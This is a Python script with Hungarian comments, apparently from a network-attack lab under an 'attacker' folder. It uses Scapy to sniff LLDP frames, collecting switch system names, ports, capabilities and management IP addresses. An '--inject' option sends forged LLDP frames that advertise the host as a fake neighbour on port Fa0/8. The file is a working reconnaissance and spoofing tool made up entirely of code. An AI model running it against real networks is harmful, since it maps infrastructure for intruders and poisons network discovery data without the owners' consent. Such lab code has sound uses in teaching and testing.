#!/usr/bin/env python3
r"""LLDPDU-k passzív gyűjtése (rendszernév, port, képességek, menedzsment-IP),
plusz opcionálisan HAMIS LLDP-bejegyzés injektálása.
LLDP: IEEE-szabvány, ethertype 0x88CC, multicast 01:80:c2:00:00:0e.

Futtatás (Linux/macOS): sudo python attacker/lldp_recon.py eth0 [--inject]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\lldp_recon.py "Ethernet" [--inject]
"""
import sys
from scapy.all import Ether, sendp, conf
from scapy.contrib.lldp import (LLDPDUManagementAddress, LLDPDUPortID,
                                LLDPDUSystemCapabilities, LLDPDUSystemName)

from _common import (pick_iface, mac_of, ensure_utf8_stdout,
                     ensure_privileges, sniff_for)

LLDP_DST, LLDP_ETHTYPE = "01:80:c2:00:00:0e", 0x88CC


def tlv(tlv_type, payload):
    """LLDP TLV fejléc: 7 bit típus + 9 bit hossz, 16 bitben csomagolva."""
    if len(payload) > 511:
        raise ValueError("Túl hosszú LLDP TLV payload")
    return ((tlv_type << 9) | len(payload)).to_bytes(2, "big") + payload


def build_fake_lldp(our_mac):
    chassis = tlv(1, b"\x04" + bytes.fromhex(our_mac.replace(":", "")))
    port = tlv(2, b"\x03" + b"Fa0/8")       # subtype 3 = interface name
    ttl = tlv(3, b"\x00\x78")               # 120 másodperc
    return chassis + port + ttl + tlv(0, b"")  # End-of-LLDPDU: 00 00

def _as_text(value):
    """LLDP ASCII-TLV-k szöveges megjelenítése (a Scapy néha hex-stringet ad)."""
    if isinstance(value, str) and ":" in value:
        try:
            value = bytes.fromhex(value.replace(":", ""))
        except ValueError:
            return value
    if isinstance(value, bytes):
        return value.decode("utf-8", "replace").rstrip("\x00")
    return str(value)


def _format_ip(addr):
    """IPv4 menedzsment-cím szöveges alakja; más típusnál hex/ASCII."""
    if isinstance(addr, bytes) and len(addr) == 4:
        return ".".join(str(octet) for octet in addr)
    return _as_text(addr) or "(nincs)"


def show_lldp(pkt):
    print(f"[+] LLDPDU látva: {pkt[Ether].src}, {len(pkt)} bájt")
    name = pkt.getlayer(LLDPDUSystemName)
    if name is not None:
        print(f"    Rendszernév: {_as_text(name.system_name)}")
    port = pkt.getlayer(LLDPDUPortID)
    if port is not None:
        print(f"    Port: {_as_text(port.id)}")
    caps = pkt.getlayer(LLDPDUSystemCapabilities)
    if caps is not None:
        enabled = [field.name for field in caps.fields_desc
                   if field.name.endswith("_enabled") and getattr(caps, field.name, 0)]
        print(f"    Képességek: {', '.join(enabled) or 'nincs'}")
    mgmt = pkt.getlayer(LLDPDUManagementAddress)
    if mgmt is not None:
        print(f"    Menedzsment-IP: {_format_ip(mgmt.management_address)}")
    print("    Payload (első 64 bájt):", bytes(pkt)[:64].hex())


def iface_arg(args):
    """A kapcsolók (`--inject`) nem interfésznév: az első nem-flag argumentum."""
    return next((a for a in args if not a.startswith("--")), None)


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(iface_arg(sys.argv[1:]))
    conf.iface = iface
    our_mac = mac_of(iface)
    if "--inject" in sys.argv:
        frame = Ether(dst=LLDP_DST, src=our_mac, type=LLDP_ETHTYPE) / \
                build_fake_lldp(our_mac)
        print(f"[*] Hamis LLDPDU injektálása (chassis = {our_mac})...")
        for _ in range(5):
            sendp(frame, verbose=0, iface=iface)
    print(f"[*] LLDP-figyelés a(z) {iface}-n 30 mp-ig...")
    sniff_for(30, iface=iface,
              lfilter=lambda p: Ether in p and p[Ether].type == LLDP_ETHTYPE,
              prn=show_lldp)

if __name__ == "__main__":
    main()
